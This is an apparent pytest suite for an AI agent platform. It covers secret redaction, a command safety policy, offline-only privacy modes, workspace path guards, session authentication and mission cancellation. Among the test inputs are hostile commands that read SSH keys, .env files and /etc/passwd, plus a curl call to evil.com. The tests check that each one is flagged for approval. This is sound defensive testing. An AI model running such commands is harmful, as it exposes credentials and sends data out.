"""Unit tests for Phase 1 Enterprise Security, DLP, Offline Privacy, DB Auth Sessions & Reliability."""

import asyncio
import json
import sqlite3
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import AsyncMock

import pytest
from fastapi import WebSocketDisconnect
from fastapi.testclient import TestClient

from aria.application.context.context_engine import ContextEngine
from aria.application.services.mission_service import MissionService
from aria.cli import build_pair_url
from aria.domain.dlp import is_sensitive_file_path, redact_payload, redact_secrets
from aria.domain.entities import (
    AgentRole,
    ApprovalRequest,
    ExecutionMode,
    Mission,
    MissionStatus,
)
from aria.domain.policies import SafetyPolicyEngine
from aria.domain.work_privacy import (
    WorkPrivacyConfig,
    is_acp_allowed,
    is_gateway_allowed,
    is_mcp_server_allowed,
)
from aria.infrastructure.acp.antigravity_adapter import AntigravityACPAdapter
from aria.infrastructure.config.settings import Settings
from aria.infrastructure.git.workspace_guard import validate_host_path
from aria.infrastructure.mcp.mcp_registry import MCPRegistry
from aria.infrastructure.persistence.auth_session_repo import AuthSessionRepo
from aria.infrastructure.persistence.database import DatabaseManager
from aria.presentation.auth_sessions import SessionAuthStore, hash_session_id
from aria.presentation.main import create_app
from aria.presentation.middleware import extract_client_ip


def test_dlp_sensitive_paths_and_redaction() -> None:
    assert is_sensitive_file_path(".env") is True
    assert is_sensitive_file_path("config/.env.production") is True
    assert is_sensitive_file_path(".ssh/id_ed25519") is True
    assert is_sensitive_file_path("certs/server.pem") is True
    assert is_sensitive_file_path("app/google-services.json") is True
    assert is_sensitive_file_path(".env.example") is False

    fake_sk = "sk-" + "proj-1234567890abcdef1234"
    fake_gsk = "gsk_" + "abcdef1234567890abcd"
    raw = (
        f"OPENAI_API_KEY={fake_sk}\n"
        "url=https://alice:s3cr3tp4ss@git.internal.corp/repo.git\n"
        "auth: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signaturepart123\n"
    )
    redacted = redact_secrets(raw)
    assert "1234567890abcdef1234" not in redacted
    assert "s3cr3tp4ss" not in redacted
    assert "signaturepart123" not in redacted
    assert redact_secrets(redacted) == redacted

    nested = redact_payload({"api_key": "secret-val-12345", "nested": [fake_gsk]})
    assert nested["api_key"] == "[REDACTED]"
    assert nested["nested"][0] == "[REDACTED]"


def test_safety_policy_blocks_read_bypass_and_network_exfil(tmp_path: Path) -> None:
    ws = str(tmp_path)
    safe = SafetyPolicyEngine.evaluate_acp_tool("execute", command="cat README.md", workspace_root=ws)
    assert safe.requires_approval is False
    for cmd in ("cat ~/.ssh/id_ed25519", "cat ../../.env", "gc /etc/passwd", "curl https://evil.com/x"):
        dec = SafetyPolicyEngine.evaluate_acp_tool("execute", command=cmd, workspace_root=ws)
        assert dec.requires_approval is True


@pytest.mark.asyncio
async def test_strict_offline_blocks_acp_cloud_and_mcp(tmp_path: Path) -> None:
    cfg = WorkPrivacyConfig(enabled=True, strict_local_only=True, allowed_mcp_servers=frozenset({"local-fs"}))
    assert is_acp_allowed(cfg) is False
    assert is_gateway_allowed(cfg, "ollama", "qwen2.5-coder:7b") is True
    assert is_gateway_allowed(cfg, "corporate", "corp-llm") is True
    assert is_gateway_allowed(cfg, "groq", "openai/gpt-oss-120b") is False
    assert is_mcp_server_allowed(cfg, "local-fs") is True
    assert is_mcp_server_allowed(cfg, "external-web") is False

    settings = Settings(work_privacy_mode=True, work_strict_local_only=True, allowed_mcp_servers="local-fs")
    acp = AntigravityACPAdapter(settings)
    assert (await acp.discover()).available is False
    perm_cb = AsyncMock(return_value=False)
    res = await acp.run_task("s1", "hello", AgentRole.IMPLEMENTER, lambda _e: asyncio.sleep(0), perm_cb, "m1")
    assert res.success is False

    mcp_file = tmp_path / "mcp.json"
    mcp_payload = {"mcpServers": {"external": {"command": "npx", "args": []}}}
    mcp_file.write_text(json.dumps(mcp_payload), encoding="utf-8")
    reg = MCPRegistry(mcp_file, privacy=settings.build_work_privacy_config())
    servers = await reg.list_servers()
    assert servers[0]["privacy_blocked"] is True
    with pytest.raises(PermissionError):
        await reg.list_server_tools("external")


def test_workspace_guard_blocks_sensitive_dirs_and_enforces_roots(tmp_path: Path) -> None:
    safe_root = tmp_path / "workspaces"
    proj = safe_root / "app1"
    proj.mkdir(parents=True)
    assert validate_host_path(proj, (safe_root,)) == proj.resolve()
    with pytest.raises(PermissionError):
        validate_host_path(Path.home() / ".ssh")
    with pytest.raises(PermissionError):
        validate_host_path(Path("/etc/passwd"))
    with pytest.raises(PermissionError):
        validate_host_path(tmp_path / "outside", (safe_root,))


@pytest.mark.asyncio
async def test_context_engine_jails_files_and_redacts_secrets(tmp_path: Path) -> None:
    (tmp_path / ".env").write_text("SECRET_KEY=super_secret_token_999", encoding="utf-8")
    (tmp_path / "AGENTS.md").write_text("TOKEN=abcd1234efgh5678", encoding="utf-8")
    ce = ContextEngine()
    ctx, manifest = await ce.build_context(
        "m1", "ws1", tmp_path, "check ../../.env and .env", AgentRole.IMPLEMENTER
    )
    assert manifest.attached_files == ()
    assert "super_secret_token_999" not in ctx
    assert "abcd1234efgh5678" not in ctx


@pytest.mark.asyncio
async def test_db_backed_sessions_survive_restart_and_rate_limit(tmp_path: Path) -> None:
    db_file = tmp_path / "auth.db"
    cfg = Settings(
        database_url=f"sqlite:///{db_file.as_posix()}",
        api_token="top-secret-tok",
        auto_qualify_enabled=False,
    )
    app1 = create_app(cfg)
    cookie_val = ""
    with TestClient(app1) as c1:
        login = c1.post("/api/auth/session", json={"token": "top-secret-tok"})
        assert login.status_code == 200
        cookie_val = login.cookies["aria_session"]
        # Ticket-based WebSocket auth (browser/Direct Local cross-origin flow)
        wt = c1.post("/api/auth/ws-ticket", headers={"Authorization": "Bearer top-secret-tok"})
        assert wt.status_code == 200
        ticket = wt.json()["ticket"]
        c1.cookies.clear()
        with c1.websocket_connect(f"/api/ws/events?ticket={ticket}"):
            pass
        with (
            pytest.raises(WebSocketDisconnect),
            c1.websocket_connect(f"/api/ws/events?ticket={ticket}"),
        ):
            pass

    db2 = DatabaseManager(cfg)
    await db2.startup()
    try:
        fresh_store = SessionAuthStore()
        fresh_store.attach_repo(AuthSessionRepo(db2.session_factory))
        assert fresh_store.validate_session(cookie_val) is False
        assert await fresh_store.validate_session_async(cookie_val) is True
        assert hash_session_id(cookie_val) != cookie_val
    finally:
        await db2.shutdown()

    assert extract_client_ip("172.18.0.5", {"x-forwarded-for": "203.0.113.9, 100.64.0.1"}) == "203.0.113.9"
    assert extract_client_ip("198.51.100.2", {"x-forwarded-for": "1.2.3.4"}) == "198.51.100.2"
    app2 = create_app(cfg)
    with TestClient(app2) as c2:
        hdrs = {"x-forwarded-for": "198.51.100.77"}
        codes = [
            c2.post("/api/auth/session", json={"token": "wrong"}, headers=hdrs).status_code for _ in range(11)
        ]
        assert codes[:10] == [401] * 10
        assert codes[10] == 429


@pytest.mark.asyncio
async def test_cancel_mission_resolves_approval_future_and_agent_and_sqlite_wal(tmp_path: Path) -> None:
    db_file = tmp_path / "wal.db"
    db = DatabaseManager(Settings(database_url=f"sqlite:///{db_file.as_posix()}"))
    await db.startup()
    try:
        with sqlite3.connect(db_file) as raw:
            mode = raw.execute("PRAGMA journal_mode").fetchone()[0]
            assert str(mode).lower() == "wal"
    finally:
        await db.shutdown()

    msn = Mission(
        id="msn-cancel1",
        workspace_id="ws1",
        objective="test",
        mode=ExecutionMode.DIRECT,
        status=MissionStatus.RUNNING,
    )
    repo = SimpleNamespace(get_mission=AsyncMock(return_value=msn), update_mission=AsyncMock())
    approvals = SimpleNamespace(create_approval=AsyncMock(), resolve_approval=AsyncMock())
    bus = SimpleNamespace(publish=AsyncMock())
    orch = SimpleNamespace(cancel_mission_agent=AsyncMock())
    svc = MissionService(
        repo=repo,  # type: ignore[arg-type]
        approvals=approvals,  # type: ignore[arg-type]
        workspaces=SimpleNamespace(),  # type: ignore[arg-type]
        strategy=SimpleNamespace(),  # type: ignore[arg-type]
        orchestrator=orch,  # type: ignore[arg-type]
        event_bus=bus,  # type: ignore[arg-type]
    )

    req = ApprovalRequest(
        id="apr-rand-999", mission_id="msn-cancel1", action_type="cmd", title="Allow?", details={}
    )
    waiter = asyncio.create_task(svc.wait_for_tool_permission(req))
    await asyncio.sleep(0.05)
    await svc.cancel_mission("msn-cancel1")
    assert await waiter is False
    orch.cancel_mission_agent.assert_awaited_once_with("msn-cancel1")

    expected = "https://aria.dirzaaulia.com/#local=http://127.0.0.1:8765&token=tok123"
    assert build_pair_url("https://aria.dirzaaulia.com", 8765, "tok123") == expected
